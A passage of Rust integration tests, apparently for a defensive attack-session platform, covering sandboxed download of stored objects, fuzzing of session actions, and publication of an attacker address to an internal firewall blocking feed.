    c.check("downloadObject", &r);
    assert!(r.text().contains("/archive"), "{}", r.text());

    // What the platform built is served whatever its first bytes (the response is still an
    // opaque, sandboxed attachment). A catalogue that only calls it a recording does not
    // identify it.
    let keylog = put(b"<?xml version=\"1.0\"?><keylog/>").await;
    assert_eq!(get(keylog).await.code(), "policy_violation");
    assert!(catalog.register(keylog, ObjectKind::Recording));
    assert_eq!(get(keylog).await.code(), "policy_violation");
    common::built(h, keylog).await;
    let r = get(keylog).await;
    assert_eq!(r.status, StatusCode::OK);
    c.check("downloadObject", &r);
    assert_eq!(r.headers["content-type"], "application/octet-stream");
    assert!(
        r.headers["content-security-policy"]
            .to_str()
            .unwrap()
            .starts_with("default-src 'none'")
    );
    let ok = w.audited("downloadObject");
    assert_eq!(ok.len(), 2);
    assert_eq!(ok[1]["detail"]["kind"], "recording");
}

#[test]
fn arbitrary_action_requests_never_fail_inside() {
    let rt = tokio::runtime::Builder::new_multi_thread()
        .worker_threads(2)
        .enable_all()
        .build()
        .unwrap();
    let t = rt.block_on(setup());
    let w = &t.w;
    let c = w.h.contract();
    let tok = w.h.token("adm", &["admin"]);
    let sid = w.session(Spec::http(PUBLIC, "/x").stage(AttackStage::Trigger));
    let actions = [
        "replay_in_lab",
        "draft_rule",
        "open_case",
        "block_source",
        "watch",
        "end_session",
        "hand_over_to_twin",
        "nope",
    ];
    let keys = [
        "reason",
        "format",
        "title",
        "ttl_seconds",
        "transactions",
        "note",
        "x",
    ];
    let value = prop_oneof![
        "\\PC{0,64}".prop_map(Value::from),
        any::<i64>().prop_map(Value::from),
        any::<bool>().prop_map(Value::from),
        Just(Value::Null),
        proptest::collection::vec("\\PC{0,8}", 0..4).prop_map(|v| json!(v)),
    ];
    let strategy = (
        0..actions.len(),
        proptest::collection::vec((0..keys.len(), value), 0..5),
    );
    let mut runner = TestRunner::new(Config {
        cases: 160,
        failure_persistence: None,
        ..Config::default()
    });
    runner
        .run(&strategy, |(a, fields)| {
            let mut body = json!({});
            for (k, v) in fields {
                body[keys[k]] = v;
            }
            let r = rt.block_on(w.h.post(&act(sid, actions[a]), &tok, body.clone()));
            prop_assert!(
                r.status.as_u16() != 500,
                "{} {body}: {}",
                actions[a],
                r.text()
            );
            c.check("runSessionAction", &r);
            Ok(())
        })
        .unwrap();
}

#[tokio::test]
async fn blocking_publishes_to_the_internal_blocking_feed() {
    // No blocking feed injected: the sharing module's publication engine is the feed.
    let w = World::new(|b| b).await;
    let c = w.h.contract();
    let ana = w.h.token("ana", &["analyst"]);
    let sid = w.session(Spec::http(PUBLIC, "/remote/logincheck").stage(AttackStage::Execution));
    let url = act(sid, "block_source");
    let reason = json!({"reason": "exploit of a known flaw", "ttl_seconds": 3600});
    // Without an internal blocking feed, nothing is published.
    let r = w.h.post(&url, &ana, reason.clone()).await;
    assert_eq!(r.code(), "policy_violation", "{}", r.text());
    assert!(
        r.json["detail"]
            .as_str()
            .unwrap_or("")
            .starts_with("no_feed"),
        "{}",
        r.text()
    );
    c.check("runSessionAction", &r);
    let attempts = w.audited("sessions.action.block_source").len();
    let r = w
        .h
        .post(
            "/api/v1/feeds",
            &ana,
            json!({"name": "Firewall block list", "purpose": "blocking", "kinds": ["address"], "format": "plain"}),
        )
        .await;
    assert_eq!(r.status, StatusCode::CREATED, "{}", r.text());
    let feed = r.json["id"].as_str().unwrap().to_owned();
    let r = w.h.post(&url, &ana, reason).await;
    assert_eq!(r.status, StatusCode::ACCEPTED, "{}", r.text());
    c.check("runSessionAction", &r);
    assert_eq!(r.json["feed_entry"]["address"], PUBLIC);
    let r =
        w.h.get(&format!("/api/v1/feeds/{feed}/entries"), &ana)
            .await;
    assert_eq!(r.status, StatusCode::OK, "{}", r.text());
    let items = r.json["items"].as_array().unwrap();
    assert_eq!(items.len(), 1, "{}", r.text());
    assert_eq!(items[0]["value"], PUBLIC);
    assert_eq!(items[0]["sessions"][0], sid.to_string());
    assert_eq!(items[0]["max_stage"], "execution");
    // The intent is recorded before the publication, once per attempt.
    assert_eq!(
        w.audited("sessions.action.block_source").len(),
        attempts + 1
    );
}
